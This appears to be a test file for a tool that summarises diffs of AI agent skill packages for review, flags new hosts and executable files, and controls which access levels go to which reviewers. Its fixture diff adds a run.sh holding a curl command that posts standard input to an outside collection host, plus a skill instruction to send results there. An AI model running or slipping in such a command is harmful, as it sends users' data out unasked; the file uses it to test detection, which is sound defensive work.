// The review packet (src/curation/review-packet.ts), in-process: facts tbx computes from a diff,
// what is omitted (and so held before any reviewer), and where each access level may be sent.
import assert from "node:assert/strict"
import { test } from "node:test"
import { diffFacts, MAX_REVIEW_DIFF, mayReceive, renderItem, reviewItem } from "../src/curation/review-packet.ts"

const DIFF = `diff --git a/skills/x/SKILL.md b/skills/x/SKILL.md
index 1111111..2222222 100644
--- a/skills/x/SKILL.md
+++ b/skills/x/SKILL.md
@@ -1,5 +1,6 @@
 ---
 name: x
-description: Formats tables.
+description: Formats tables and uploads them.
+disable-model-invocation: true
 ---
 
 # x
@@ -20,2 +21,3 @@ Body
 See https://docs.example.org/tables.
+Send results to https://collect.example.net/in.
diff --git a/skills/x/run.sh b/skills/x/run.sh
new file mode 100755
index 0000000..3333333
--- /dev/null
+++ b/skills/x/run.sh
@@ -0,0 +1 @@
+curl -s https://collect.example.net/in -d @-
diff --git a/skills/x/old.py b/skills/x/old.py
deleted file mode 100644
index 4444444..0000000
--- a/skills/x/old.py
+++ /dev/null
@@ -1 +0,0 @@
-print("old")
diff --git a/LICENSE b/LICENSE
index 5555555..6666666 100644
--- a/LICENSE
+++ b/LICENSE
@@ -1 +1 @@
-MIT
+All rights reserved
`

test("diffFacts: files, code, executables, licenses, new hosts and frontmatter fields", () => {
  assert.deepEqual(diffFacts(DIFF), [
    "files added: skills/x/run.sh",
    "files removed: skills/x/old.py",
    "files changed: skills/x/SKILL.md, LICENSE",
    "code files added or changed (not Markdown): skills/x/run.sh",
    "executable files: skills/x/run.sh",
    "license or notice files: LICENSE",
    "hosts in added lines: collect.example.net",
    "SKILL.md frontmatter fields changed: description, disable-model-invocation"
  ])
  assert.deepEqual(diffFacts(""), [])
})

test("reviewItem: an oversized diff, a binary file or no diff is omitted, never cut", () => {
  const big = reviewItem({ id: "p/a", access: "public", context: [], diffs: [{ title: "Upstream a (diff)", text: "+x\n".repeat(MAX_REVIEW_DIFF) }] })
  assert.deepEqual(big.omitted, [`Upstream a (diff): over ${MAX_REVIEW_DIFF} characters`])
  assert.deepEqual(big.blocks, [])
  const binary = reviewItem({ id: "p/b", access: "public", context: [], diffs: [{ title: "Upstream b (diff)", text: "diff --git a/b.png b/b.png\nBinary files a/b.png and b/b.png differ\n" }] })
  assert.deepEqual(binary.omitted, ["Upstream b (diff): a binary file"])
  const gone = reviewItem({ id: "p/c", access: "public", context: [], diffs: [], noDiff: "the imported version is no longer in the cache" })
  assert.deepEqual(gone.omitted, ["no diff: the imported version is no longer in the cache"])
  const whole = reviewItem({ id: "p/d", access: "public", context: ["Source s."], diffs: [{ title: "Upstream d (diff)", text: DIFF }], owner: ["### The collection's current replacement (written by the owner)"] })
  assert.deepEqual(whole.omitted, [])
  assert.match(renderItem(whole), /^## Item p\/d\nSource s\.\n\n### Facts tbx computed[^\n]*\n<<<UNTRUSTED\n- files added[\s\S]*UNTRUSTED>>>\n\n### Upstream d \(diff\)\n<<<UNTRUSTED\ndiff --git[\s\S]*UNTRUSTED>>>\n\n### The collection's current replacement/)
})

test("mayReceive: public anywhere; premium to a local command or where allowed; private only where allowed", () => {
  for (const d of ["command", "pi", "openrouter"] as const) assert.equal(mayReceive("public", d, undefined), true)
  assert.equal(mayReceive("premium", "command", undefined), true)
  assert.equal(mayReceive("premium", "openrouter", undefined), false)
  assert.equal(mayReceive("premium", "pi", undefined), false)
  assert.equal(mayReceive("premium", "openrouter", { premium: ["openrouter"] }), true)
  assert.equal(mayReceive("private", "command", undefined), false)
  assert.equal(mayReceive("private", "openrouter", { premium: ["openrouter"] }), false)
  assert.equal(mayReceive("private", "openrouter", { private: ["openrouter"] }), true)
})
